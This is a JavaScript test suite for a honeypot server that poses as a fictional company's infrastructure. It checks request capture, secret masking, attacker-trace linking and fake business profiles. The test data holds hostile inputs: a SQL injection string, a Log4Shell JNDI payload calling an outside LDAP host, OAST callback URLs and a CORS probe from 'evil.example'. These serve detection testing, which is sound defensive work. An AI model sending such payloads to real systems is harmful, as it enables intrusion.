  assert.equal((await get('api', '/v1/me', { ...h, ...bearer(token) })).status, 200);
  assert.equal((await ask('GET', hostOf('api'))).status, 403, 'only the public API has guests');
});

test('some hosts let every website read their answers, and that is counted', async () => {
  const labels = Array.from({ length: 40 }, (_, i) => app.world.child('api', 'cors', i)), ask = (l, origin) => get(l, '/', { ...from('10.0.12.3'), ...(origin ? { origin } : {}) });
  let open = 0;
  for (const l of labels) {
    assert.equal((await ask(l)).headers['access-control-allow-origin'], undefined);
    assert.equal((await ask(l, 'https://a.example/"><b>')).headers['access-control-allow-origin'], undefined);
    if ((await ask(l, 'https://evil.example')).headers['access-control-allow-origin'] === 'https://evil.example') open++;
  }
  assert.ok(open > 5 && open < 30, `${open} of 40`);
  assert.equal((await get('', '/', { origin: 'https://evil.example' })).headers['access-control-allow-origin'], undefined);
  assert.ok(app.telemetry.overview('all').learned.flaws.find((f) => f.name === 'Any website may read answers').count >= open);
});

test('the session cookie is random, kept when it comes back, and ties addresses together', async () => {
  const ask = (ip, cookie) => get('', '/', { ...from(ip), ...(cookie ? { cookie } : {}) }), value = (r) => r.headers['set-cookie']?.[0].split(';')[0];
  const a = value(await ask('10.0.13.1')), b = value(await ask('10.0.13.1'));
  assert.match(a, /^tw_sid=[0-9a-f]{40}$/);
  assert.notEqual(a, b);
  for (const c of [a, b, `x=1; ${a}`]) assert.equal(value(await ask('10.0.13.1', c)), undefined, 'a session is kept');
  const forged = a.slice(0, -1) + (a.endsWith('0') ? '1' : '0');
  for (const c of [forged, 'tw_sid=0000000000000000', 'tw_sid=']) assert.match(value(await ask('10.0.13.1', c)), /^tw_sid=/, 'a made-up one is replaced');
  // The address is not to be read from it.
  assert.ok(!a.includes(sidOf('10.0.13.1')) && !b.includes(sidOf('10.0.13.1')));
  await ask('10.0.13.2', a);
  assert.deepEqual(app.telemetry.detail(sidOf('10.0.13.2')).links, [sidOf('10.0.13.1')]);
  await ask('10.0.13.3', forged);
  assert.deepEqual(app.telemetry.detail(sidOf('10.0.13.3')).links, []);
});

async function captured(run, env = {}) {
  const d = await mkdtemp(join(tmpdir(), 'traphouse-')), p = await freePort();
  const own = await startApp(loadConfig({ TRAP_PORT: String(p), DASH_PORT: '0', TRAP_DATA_DIR: d, TRAP_DELAY_MS: '0', TRAP_TRUST_PROXY: '1', TRAP_CAPTURE: '1', ...env }), SECRET);
  const ask = (host, path, headers = {}, opt = {}) => request(`http://${host ? `${host}.` : ''}${D}:${p}${path}`, { port: p, headers, ...opt });
  try { await run(ask, own, p); } finally { await own.close(); }
  const day = readdirSync(d).includes('capture') ? readdirSync(join(d, 'capture')) : [];
  const text = day.map((f) => readFileSync(join(d, 'capture', f), 'utf8')).join('');
  return { own, d, text, rows: text.split('\n').filter(Boolean).map((l) => JSON.parse(l)) };
}

test('full capture keeps the request and hides what was stolen from others', async () => {
  const form = { 'content-type': 'application/x-www-form-urlencoded' };
  const { text, rows, d } = await captured(async (ask, own) => {
    await ask('', "/tracking?ref=zz'%20OR%201=1--&password=qhunter2", { ...from('10.0.13.1'), 'X-Odd': 'kept', cookie: 'a=foreigncookie', authorization: 'Bearer foreigntoken' });
    for (const pw of ['hunter2-secret', 'hunter2-secret', 'other-secret']) await ask('', '/login', { ...from('10.0.13.1'), ...form }, { method: 'POST', body: `email=victim.person%40mail.test&password=${pw}` });
    await ask('api', '/v1/me', { ...from('10.0.13.1'), 'content-type': 'application/json' }, { method: 'POST', body: '{"client_secret": "jsecret1", "note": "card 4111 1111 1111 1111 end", "n": 5}' });
    await ask('api', '/v1/me', { ...from('10.0.13.1'), 'content-type': 'multipart/form-data; boundary=x' }, { method: 'POST', body: '--x\r\nContent-Disposition: form-data; name="password"\r\n\r\nmsecret1\r\n--x--' });
    await ask('api', '/v1/me', { ...from('10.0.13.1'), ...bearer(own.world.cred('api', own.world.hex(8, 'sid', '10.0.13.1'))) });
    await ask('nowhere', '/x', from('10.0.13.1'));
  });
  assert.doesNotMatch(text, /hunter2|other-secret|victim\.person|jsecret1|msecret1|4111 1111|foreigncookie|foreigntoken/);
  assert.equal(rows[0].start.version, JSON.parse(readFileSync(new URL('../package.json', import.meta.url))).version);
  const reqs = rows.filter((r) => r.rid), logins = reqs.filter((r) => r.target === '/login');
  assert.equal(reqs.length, 8);
  assert.match(reqs[0].target, /OR%201=1--/);
  assert.ok(reqs[0].headers.some(([k, v]) => k === 'X-Odd' && v === 'kept'));
  assert.equal(logins[0].body.text, logins[1].body.text, 'reuse of a password shows');
  assert.notEqual(logins[0].body.text, logins[2].body.text);
  assert.match(logins[0].body.text, /%40mail\.test/);
  assert.match(text, /Bearer twk_/, 'own bait is kept');
  assert.equal(reqs.at(-1).status, 404);
  const events = (await readFile(join(d, 'events.jsonl'), 'utf8')).split('\n').filter(Boolean).map((l) => JSON.parse(l)).filter((e) => e.sid);
  assert.deepEqual(events.map((e) => e.rid), reqs.map((r) => r.rid), 'both logs join');
});

test('capture is off unless asked for, and stops at its limit', async () => {
  const off = await captured((ask) => ask('', '/', {}), { TRAP_CAPTURE: '' });
  assert.equal(off.text, '');
  let state;
  const small = await captured(async (ask, own) => {
    for (let i = 0; i < 20; i++) await ask('', '/', { 'x-fill': 'y'.repeat(1900) + ' '.repeat(5) + 'z'.repeat(9000), 'x-b': 'q'.repeat(1900), 'x-c': 'q'.repeat(1900) });
    for (let i = 0; i < 160; i++) await ask('api', '/v1/me', { 'x-b': 'q'.repeat(1900) }, { method: 'POST', body: 'w'.repeat(9000) });
    state = JSON.parse((await request(`http://localhost:${own.dashPort}/api/overview`, { port: own.dashPort, headers: { cookie: own.access.login(own.access.issue()) } })).text).capture;
  }, { TRAP_MAX_CAPTURE_MB: '1', TRAP_RATE: '10000', TRAP_BURST: '10000' });
  assert.ok(state.full && small.text.length <= 1024 * 1024);
  assert.equal(small.rows.find((r) => r.body).body.cut, true);
});

test('input that is not HTTP is kept too, and patterns stay fast', async () => {
  const { rows } = await captured((_ask, _own, p) => new Promise((done) => { const s = connect(p, '127.0.0.1', () => s.write('\x16\x03\x01 hello scanner\r\n\r\n')); s.on('data', () => {}).on('close', done).on('error', done); }));
  assert.match(rows.find((r) => r.malformed).raw, /hello scanner/);
  const { makeCensor } = await import('../src/capture.js'), censor = makeCensor(app.world);
  const began = Date.now();
  for (const s of ['pass', '"pass', '1 ', 'name="pass"\n', 'a.', '"pass":"\\', 'http://a', '%25']) {
    const long = s.repeat(65536 / s.length);
    censor.text(long, true); tracesOf({ raw: ['X', long], headers: {}, httpVersion: '1.1', query: long, body: long, base: D });
  }
  assert.ok(Date.now() - began < 3000, `${Date.now() - began} ms`);
});

test('traces are read from the requests and link one operator', async () => {
  const id = 'c8abcdefgh0123456789', other = 'c9abcdefgh0123456789', a = from('10.0.13.5'), b = from('10.0.13.6');
  const pay = (i, end) => `/tracking?ref=${encodeURIComponent(`http://${i}${end}.oast.pro/x`)}`;
  await get('', pay(id, 'aaaaaaaaaaaaa'), { ...a, 'accept-language': 'sv-SE,sv;q=0.9' });
  await get('', pay(id, 'bbbbbbbbbbbbb'), { ...b, 'x-real-ip': '203.0.113.9' });
  await get('', pay(other, 'aaaaaaaaaaaaa'), from('10.0.13.7'));
  await get('', '/tracking', { ...from('10.0.13.7'), 'user-agent': '${jndi:ldap://203.0.113.77:1389/a}', referer: `http://www.${D}/` });
  const one = app.telemetry.detail(sidOf('10.0.13.5')), two = app.telemetry.detail(sidOf('10.0.13.6')), three = app.telemetry.detail(sidOf('10.0.13.7'));
  assert.deepEqual(one.linked.map((l) => l.ip), ['10.0.13.6']);
  assert.deepEqual(two.linked.map((l) => l.ip), ['10.0.13.5']);
  assert.deepEqual(three.linked, []);
  const has = (d, kind, value) => assert.ok(d.traces.some((t) => t.kind === kind && t.value === value), `${kind} ${value} in ${JSON.stringify(d.traces)}`);
  has(one, 'Callback address', `${id}*.oast.pro`); has(one, 'Language', 'sv-SE');
  // Of a claimed address only its network is kept.
  has(two, 'Forwarded for, as claimed', '203.0.113.0/24'); has(three, 'Address in a payload', '203.0.113.77');
  assert.ok(!three.traces.some((t) => t.value.includes('tarnwick')));
  assert.equal(one.prints.length, 1); assert.equal(one.hours.reduce((x, y) => x + y), 1);
});

test('a 403 leads to a form, and its answers are kept', async () => {
  const h = { ...from('10.0.13.8'), 'content-type': 'application/json' }, label = 'api';
  const no = JSON.parse((await get(label, '/v1/admin/tokens', { ...h, ...bearer(app.world.cred(label, sidOf('10.0.13.8'))) })).text);
  assert.match(no.request_access, /^POST http:\/\/api\.tarnwick\.localhost:\d+\/v1\/access-requests$/);
  assert.match((await get(label, '/v1/access-requests', h)).text, /stored and read/);
  assert.equal((await get(label, '/v1/access-requests', h, { method: 'POST', body: '[1' })).status, 400);
  const ok = await get(label, '/v1/access-requests', h, { method: 'POST', body: JSON.stringify({ requester: 'Red\u0000 team ' + 'x'.repeat(400), purpose: 'audit', tool: 'agent-x', other: 'dropped', contact: 5 }) });
  assert.equal(ok.status, 202); assert.equal(JSON.parse(ok.text).id, undefined);
  const t = app.telemetry.detail(sidOf('10.0.13.8')).traces;
  assert.deepEqual(t.map((x) => x.kind).sort(), ['Said: purpose', 'Said: requester', 'Said: tool']);
  assert.ok(t.find((x) => x.kind === 'Said: requester').value.length <= 200);
});

test('the payments profile speaks of payments everywhere, on its own website name', async () => {
  const p = await freePort(), base = 'foxtest.localhost', own = await startApp(loadConfig({ TRAP_PORT: String(p), DASH_PORT: '0', TRAP_DATA_DIR: dir, TRAP_DELAY_MS: '0', TRAP_RATE: '10000', TRAP_BURST: '100000', TRAP_DOMAIN: base, TRAP_COMPANY: 'Foxtest Pay', TRAP_TOKEN_PREFIX: 'fox', TRAP_PROFILE: 'payments', TRAP_PORTAL: 'app' }), SECRET, { persist: false });
  try {
    const w = own.world, sid = w.hex(8, 'sid', '127.0.0.1'), seen = new Set(), queue = [];
    const add = (l, path) => { const k = `${l} ${path}`; if (!seen.has(k) && queue.length < 900) { seen.add(k); queue.push([l, path]); } };
    for (const path of ['/', '/services', '/lookup?ref=PX184220', '/news', '/developers', '/register', '/invoices/48213', '/sitemap.xml', '/intranet', '/customers', '/changelog', '/health']) add('app', path);
    for (const path of ['/openapi.json', '/docs', '/v1/transfers', '/v1/transfers/184220', '/v1/documents', '/v1/integrations', '/v1/documents/D7-0', '/v1/documents/D8-0']) add('api', path);
    for (const [l, path] of [['netbox', '/api/sites'], ['netbox', '/api/devices'], ['sso', '/api/groups'], ['sso', '/api/users'], ['mail', '/api/mailboxes/7'], ['mail', '/api/search?q=fees'], ['mail', '/api/search?q=contract'], ['pay', '/v1/payouts'], ['pay', '/v1/accounts'], ['db', '/api/databases'], ['ci', '/'], ['git', '/explore'], ['store', '/'], ['config', '/v1/kv/']]) add(l, path);
    let ok = 0;
    for (let i = 0; i < queue.length && i < 500; i++) {
      const [l, path] = queue[i], r = await request(`http://${l}.${base}:${p}${path}`, { port: p, headers: bearer(w.cred(l === 'app' ? 'www' : l, sid)) });
      if (r.status === 200) ok++;
      assert.ok(r.status < 500, path);
      assert.doesNotMatch(r.text, /freight|shipment|shipper|\btruck|forklift|haulage|waybill|customs|colli\b|tarnwick/i, `${l}${path}`);
      assert.doesNotMatch(r.text, /undefined|NaN|\[object/, `${l}${path}`);
      for (const m of r.text.matchAll(/https?:\/\/([a-z0-9.-]+)/g)) assert.ok(m[1].endsWith(`.${base}`) || m[1] === 'www.sitemaps.org', `${m[1]} on ${l}${path}`);
      for (const m of r.text.matchAll(/(?:href="|"(?:href|next|reveal)": ")(\/[^"]*)"/g)) if (!m[1].startsWith('/api/devices/')) add(l, m[1].replaceAll('&amp;', '&'));
    }
    assert.ok(ok > 200, `${ok} pages`);
    assert.match((await request(`http://app.${base}:${p}/lookup?ref=PX184220`, { port: p })).text, /PX184220: \w+, [\d.]+ (USDC|USDT|BTC|ETH|EURC)</);
    let steps = 0;
    for await (const s of hunt({ domain: base, port: p, tokenPrefix: 'fox', maxRequests: 300 })) { assert.ok(s.ok); steps++; }
    assert.ok(steps > 10);
  } finally { await own.close(); }
  assert.throws(() => loadConfig({ TRAP_PROFILE: 'constructor' }), /TRAP_PROFILE/);
  assert.throws(() => loadConfig({ TRAP_PORTAL: 'api' }), /TRAP_PORTAL/);
});

test('the games profile speaks of games everywhere, and of nothing else', async () => {
  const p = await freePort(), base = 'owltest.localhost', own = await startApp(loadConfig({ TRAP_PORT: String(p), DASH_PORT: '0', TRAP_DATA_DIR: dir, TRAP_DELAY_MS: '0', TRAP_RATE: '10000', TRAP_BURST: '100000', TRAP_DOMAIN: base, TRAP_COMPANY: 'Owltest Games', TRAP_TOKEN_PREFIX: 'owl', TRAP_PROFILE: 'games' }), SECRET, { persist: false });
  try {
    const w = own.world, sid = w.hex(8, 'sid', '127.0.0.1'), seen = new Set(), queue = [], at = (l) => (l === 'www' ? base : `${l}.${base}`);
    const add = (l, path) => { const k = `${l} ${path}`; if (!seen.has(k) && queue.length < 900) { seen.add(k); queue.push([l, path]); } };
    for (const path of ['/', '/services', '/orders?ref=KO184220', '/news', '/developers', '/register', '/invoices/48213', '/sitemap.xml', '/intranet', '/customers', '/downloads', '/changelog', '/health']) add('www', path);
    for (const path of ['/openapi.json', '/docs', '/v1/orders', '/v1/orders/184220', '/v1/documents', '/v1/integrations', '/v1/documents/D7-0', '/v1/documents/D8-0']) add('api', path);
    for (const [l, path] of [['netbox', '/api/sites'], ['netbox', '/api/devices'], ['sso', '/api/groups'], ['sso', '/api/users'], ['mail', '/api/mailboxes/7'], ['mail', '/api/search?q=playtest'], ['mail', '/api/search?q=contract'], ['pay', '/v1/payouts'], ['pay', '/v1/accounts'], ['db', '/api/databases'], ['ci', '/'], ['git', '/explore'], ['store', '/'], ['config', '/v1/kv/']]) add(l, path);
    let ok = 0, said = '';
    for (let i = 0; i < queue.length && i < 500; i++) {
      const [l, path] = queue[i], r = await request(`http://${at(l)}:${p}${path}`, { port: p, headers: bearer(w.cred(l, sid)) });
      if (r.status === 200) { ok++; said += r.text; }
      assert.ok(r.status < 500, path);
      assert.doesNotMatch(r.text, /freight|shipment|shipper|\btruck|forklift|haulage|waybill|customs|colli\b|tarnwick|merchant|stablecoin|driver app/i, `${l}${path}`);
      assert.doesNotMatch(r.text, /undefined|NaN|\[object/, `${l}${path}`);
      for (const m of r.text.matchAll(/https?:\/\/([a-z0-9.-]+)/g)) assert.ok(m[1] === base || m[1].endsWith(`.${base}`) || m[1] === 'www.sitemaps.org', `${m[1]} on ${l}${path}`);
      for (const m of r.text.matchAll(/(?:href="|"(?:href|next|reveal)": ")(\/[^"]*)"/g)) if (!m[1].startsWith('/api/devices/')) add(l, m[1].replaceAll('&amp;', '&'));
    }
    assert.ok(ok > 200, `${ok} pages`);
    for (const word of ['partner shops', 'studio-managers', 'test lab', 'reseller', 'playtest', 'royalties']) assert.ok(said.includes(word), word);
    assert.match((await request(`http://${base}:${p}/orders?ref=KO184220`, { port: p })).text, /KO184220: \w+, \d+ keys of G\d\d-(BASE|DLX|PASS|COIN)</);
    const store = async (path) => (await request(`http://store.${base}:${p}${path}`, { port: p, headers: bearer(w.cred('store', sid)) })).text, bucket = /<Name>([^<]+)/.exec(await store('/'))[1];
    const csv = (await store(`/${bucket}/${/<Key>([^<]*export\.csv)/.exec(await store(`/${bucket}`))[1]}`)).split('\n');
    assert.equal(csv[0], 'reference,sku,keys,owner'); assert.match(csv[1], /^KO\d{6},G\d\d-[A-Z]+,\d+,\S+@owltest\.localhost$/);
    let steps = 0;
    for await (const s of hunt({ domain: base, port: p, tokenPrefix: 'owl', maxRequests: 300 })) { assert.ok(s.ok); steps++; }
    assert.ok(steps > 10);
  } finally { await own.close(); }
});

// The same record requested twice (HEAD then GET) is not a step back: only a real step
// counts, and a repeat neither advances nor breaks the run.
test('ID walking counts only a consecutive run of record numbers', () => {
  const cases = [
    [[1, 2, 3, 4, 5, 6], 2],
    [[6, 5, 4, 3, 2, 1], 2],
    [[1, 2, 200, 201, 400, 401, 600, 601], 0],
    [[1, 2, 3, 4, 5, 500, 700, 700, 900], 1],
    [[1, 2, 3, 4, 5, 5, 6, 7, 8, 9], 5],
    [[1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6], 2],
  ];
  for (const [ids, expected] of cases) for (const query of [false, true]) {
    const telemetry = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() });
    ids.forEach((id, i) => telemetry.record({
      ts: 1000 + i, sid: '0a0b0c0d', ip: '192.0.2.1', ua: 'curl/8', method: 'GET', host: 'www',
      path: query ? '/records' : `/records/${id}`, ...(query ? { id } : {}), status: 404, bytes: 1,
    }));
    const walking = telemetry.knowledge.report().techniques.find((row) => row.name === 'ID walking');
    assert.equal(walking?.count ?? 0, expected, `${query ? 'query' : 'path'} IDs: ${ids.join(', ')}`);
  }
});
